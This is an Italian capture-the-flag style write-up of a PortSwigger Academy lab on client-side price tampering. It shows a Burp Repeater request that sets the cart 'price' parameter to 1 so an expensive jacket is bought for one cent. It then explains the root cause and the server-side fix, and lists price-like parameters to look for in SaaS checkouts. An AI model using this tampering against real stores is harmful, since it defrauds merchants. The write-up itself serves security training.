# Lab 01 — Eccessiva fiducia nei controlli lato client

![Status: Solved](../assets/badges/Status-Solved.svg)
![Platform: PortSwigger Academy](../assets/badges/Platform-PortSwigger_Academy.svg)
![Category: Business Logic](../assets/badges/Category-business-logic.svg)
![Difficulty: Apprentice](../assets/badges/Difficulty-Apprentice.svg)

**Italiano** · [English](../en/business-logic/01-excessive-trust-in-client-side-controls.md) · [Indice del modulo](README.md) · [Indice generale](../README.md) · [Cheatsheet](../cheatsheets/)

| Campo | Dettaglio |
| :--- | :--- |
| **Stato** | Completato |
| **Livello** | Apprentice |
| **Tempo effettivo** | **50 s** |
| **Note sessione** | Parametro `price` esposto in chiaro nel `POST /cart` |
| **Strumento** | Burp Suite (Proxy, Repeater) |
| **Classe** | Client-Side Price Tampering (CWE-602, CWE-472) |

## Sintesi

Quando aggiungevo la giacca al carrello, il browser mandava anche il prezzo
(`price`) nella `POST /cart` e il server lo prendeva per buono. Con
`price=1` in Repeater (`302 Found` su `/product?productId=1`) la giacca è
finita nel carrello a un centesimo (`$0,01`) e ho chiuso l'ordine.

## Meccanismo e Attacco

- **Osservazione:** nel body della richiesta per la giacca (`productId=1`) c'era `price`, in
  centesimi: `133700`, cioè `$1.337,00`. Il body era
  `application/x-www-form-urlencoded`.
- **Setup:** in Repeater ho cambiato solo `price=1`, lasciando `productId=1`,
  `redir=PRODUCT` e `quantity=1`. Poi ho completato l'ordine dal carrello.

~~~text
POST /cart HTTP/2
Host: <lab-id>.web-security-academy.net
Cookie: session=<session-cookie>
Content-Type: application/x-www-form-urlencoded
Content-Length: 44

productId=1&redir=PRODUCT&quantity=1&price=1

# Risposta: HTTP/2 302 Found
# Location: /product?productId=1
~~~

- **Nota:** il server ha accettato `price=1` senza confrontarlo con il suo listino. Al
  primo test conviene usare `1`, e solo dopo provare `0` o valori negativi.

## Root Cause & Fix

- **Causa:** il server si fida del `price` mandato dal client invece di leggerlo dal
  database.
- **Fix:** accettare dal client solo `productId` e `quantity` (interi positivi) e
  prendere il prezzo dal database, sia nel carrello sia al checkout.

## Riflesso su SaaS B2B

> [!IMPORTANT]
> In upgrade di piano, add-on, preventivi e carrelli guardo se la prima
> `POST` manda `price`, `amount`, `unit_cost`, `currency` o `tier_price`.
> Anche se nella pagina sono `hidden`, possono cambiare il totale.
